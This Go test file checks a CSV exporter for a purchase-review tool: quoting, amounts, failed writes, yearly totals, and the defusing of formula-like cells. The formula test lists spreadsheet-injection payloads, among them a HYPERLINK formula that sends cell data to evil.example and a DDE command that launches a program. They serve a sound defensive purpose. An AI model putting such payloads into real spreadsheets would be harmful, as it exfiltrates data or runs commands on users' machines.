package review

import (
	"bytes"
	"context"
	"encoding/csv"
	"errors"
	"strconv"
	"strings"
	"testing"
	"time"
)

func TestWriteCSV(t *testing.T) {
	rows := []Row{
		{ID: 7, Kind: KindRefund, Date: on(2025, time.February, 12), Merchant: "Woodgrove Outfitters", AmountMinor: 18900, Currency: "USD",
			Category: "Shopping", OrderNumber: "WG-70", Description: "Returned rain jacket", ClientLink: "message://%3Cm7@mail.example%3E", WebLink: "https://mail.example/m/7"},
		{ID: 3, Kind: KindPurchase, Date: on(2025, time.January, 25), Merchant: `Woodgrove "Outfitters", Inc.`, AmountMinor: 18900, Currency: "USD",
			Category: "Shopping", OrderNumber: "WG-70", Description: "Rain jacket,\nsize M"},
		{ID: 4, Kind: KindPurchase, Date: on(2025, time.January, 27), Merchant: "Woodgrove Outfitters", AmountMinor: 18900, Currency: "USD",
			Category: "Shopping", OrderNumber: "WG-70", Description: "Rain jacket has shipped", DupOf: 3},
		{ID: 9, Kind: KindBooking, Date: on(2025, time.March, 2), Merchant: "Sakura Inn", AmountMinor: 25600, Currency: "JPY", Category: "Travel"},
		{ID: 10, Kind: KindPurchase, Date: on(2025, time.March, 2), Merchant: "Souk Al Mubarakiya", AmountMinor: 1250, Currency: "KWD"},
		{ID: 11, Kind: KindPurchase, Date: on(2025, time.March, 3), Merchant: "Corner Shop", AmountMinor: 123456789},
		{ID: 1, Kind: KindPurchase, Date: on(2024, time.December, 30), Merchant: "Last Year", AmountMinor: 100, Currency: "USD"},
		{ID: 12, Kind: KindPurchase, Date: on(2026, time.January, 1), Merchant: "Next Year", AmountMinor: 100, Currency: "USD"},
	}
	var buf bytes.Buffer
	if err := WriteCSV(&buf, 2025, rows); err != nil {
		t.Fatal(err)
	}
	want := "id,date,kind,merchant,amount,currency,category,order_number,description,duplicate_of,client_link,web_link\n" +
		"3,2025-01-25,purchase,\"Woodgrove \"\"Outfitters\"\", Inc.\",189.00,USD,Shopping,WG-70,\"Rain jacket,\nsize M\",,,\n" +
		"4,2025-01-27,purchase,Woodgrove Outfitters,189.00,USD,Shopping,WG-70,Rain jacket has shipped,3,,\n" +
		"7,2025-02-12,refund,Woodgrove Outfitters,189.00,USD,Shopping,WG-70,Returned rain jacket,,message://%3Cm7@mail.example%3E,https://mail.example/m/7\n" +
		"9,2025-03-02,booking,Sakura Inn,25600,JPY,Travel,,,,,\n" +
		"10,2025-03-02,purchase,Souk Al Mubarakiya,1.250,KWD,,,,,,\n" +
		"11,2025-03-03,purchase,Corner Shop,1234567.89,,,,,,,\n"
	if got := buf.String(); got != want {
		t.Errorf("csv:\n%s\nwant:\n%s", got, want)
	}
	// A spreadsheet reads it back as written.
	records, err := csv.NewReader(&buf).ReadAll()
	if err != nil || len(records) != 7 || records[1][3] != `Woodgrove "Outfitters", Inc.` || records[1][8] != "Rain jacket,\nsize M" {
		t.Errorf("read back %d records, %v: %q", len(records), err, records)
	}
}

// A cell that starts like a formula must reach the spreadsheet as text.
func TestWriteCSVDefusesFormulas(t *testing.T) {
	nasty := []string{
		`=HYPERLINK("https://evil.example/?"&A2,"Click for your refund")`,
		"+1+1",
		"-2+3",
		"@SUM(A1:A9)",
		"  =cmd|' /C calc'!A0",
		"\t=1+1",
		"\n=1+1",
		"\tTabbed",
	}
	harmless := []string{"Northwind Market", "A-1 Plumbing", "50% off = a deal", "dana@example.com", "", " leading space", "WG-70", "Ærø Café"}
	var rows []Row
	for i, text := range append(append([]string{}, nasty...), harmless...) {
		rows = append(rows, Row{ID: int64(i + 1), Kind: text, Date: on(2025, time.May, 1), Merchant: text, AmountMinor: -500, Currency: text,
			Category: text, OrderNumber: text, Description: text, ClientLink: text, WebLink: text})
	}
	var buf bytes.Buffer
	if err := WriteCSV(&buf, 2025, rows); err != nil {
		t.Fatal(err)
	}
	records, err := csv.NewReader(&buf).ReadAll()
	if err != nil {
		t.Fatal(err)
	}
	textColumns := []int{2, 3, 5, 6, 7, 8, 10, 11}
	for i, record := range records[1:] {
		for col, value := range record {
			trimmed := strings.TrimLeft(value, " \t\r\n")
			if trimmed != "" && strings.ContainsAny(trimmed[:1], "=+-@") || value != "" && strings.ContainsAny(value[:1], "\t\r\n") {
				t.Errorf("row %d, column %s would run as a formula: %q", i+1, csvHeader[col], value)
			}
		}
		for _, col := range textColumns {
			switch {
			case i < len(nasty) && record[col] != "'"+nasty[i]:
				t.Errorf("row %d, column %s = %q, want the text behind a single quote", i+1, csvHeader[col], record[col])
			case i >= len(nasty) && record[col] != harmless[i-len(nasty)]:
				t.Errorf("row %d, column %s = %q, want it unchanged", i+1, csvHeader[col], record[col])
			}
		}
		// An amount is never negative, so it never starts with a minus sign.
		if record[4] != "5.00" {
			t.Errorf("row %d: amount = %q", i+1, record[4])
		}
	}
}

type brokenWriter struct{}

func (brokenWriter) Write([]byte) (int, error) { return 0, errors.New("disk full") }

func TestWriteCSVReportsAFailedWrite(t *testing.T) {
	err := WriteCSV(brokenWriter{}, 2025, []Row{{ID: 1, Date: on(2025, time.May, 1)}})
	if err == nil || !strings.Contains(err.Error(), "write the spreadsheet") {
		t.Errorf("err = %v", err)
	}
}

// The export of the made-up year adds up to the review's totals once the repeats are left out.
func TestCSVOfTheYear(t *testing.T) {
	y, totals := yearTotals(t)
	rows, err := Rows(context.Background(), y.db.Reader(), 2025, time.UTC)
	if err != nil {
		t.Fatal(err)
	}
	var buf bytes.Buffer
	if err := WriteCSV(&buf, 2025, rows); err != nil {
		t.Fatal(err)
	}
	if strings.Contains(buf.String(), bodyOnly) || strings.Contains(buf.String(), "4242") {
		t.Error("the export holds mail text")
	}
	records, err := csv.NewReader(&buf).ReadAll()
	if err != nil {
		t.Fatal(err)
	}
	sums := map[string]int64{}
	repeats := 0
	for _, r := range records[1:] {
		if r[9] != "" {
			repeats++
			continue
		}
		cents, err := strconv.ParseInt(strings.ReplaceAll(r[4], ".", ""), 10, 64)
		if err != nil {
			t.Fatalf("amount %q: %v", r[4], err)
		}
		key := r[5] + " spent"
		if r[2] == KindRefund {
			key = r[5] + " back"
		}
		sums[key] += cents
		if !strings.HasPrefix(r[10], "message://") {
			t.Errorf("row %s has no link to its mail", r[0])
		}
	}
	usd, eur := totals.Money[0], totals.Money[1]
	if len(records)-1 != totals.Receipts+totals.Repeats || repeats != totals.Repeats ||
		sums["USD spent"] != usd.Spent || sums["USD back"] != usd.Refunded || sums["EUR spent"] != eur.Spent || sums["EUR back"] != eur.Refunded {
		t.Errorf("%d rows, %d repeats, sums %v; the review has %d receipts, %d repeats, USD %d/%d, EUR %d/%d",
			len(records)-1, repeats, sums, totals.Receipts, totals.Repeats, usd.Spent, usd.Refunded, eur.Spent, eur.Refunded)
	}
}
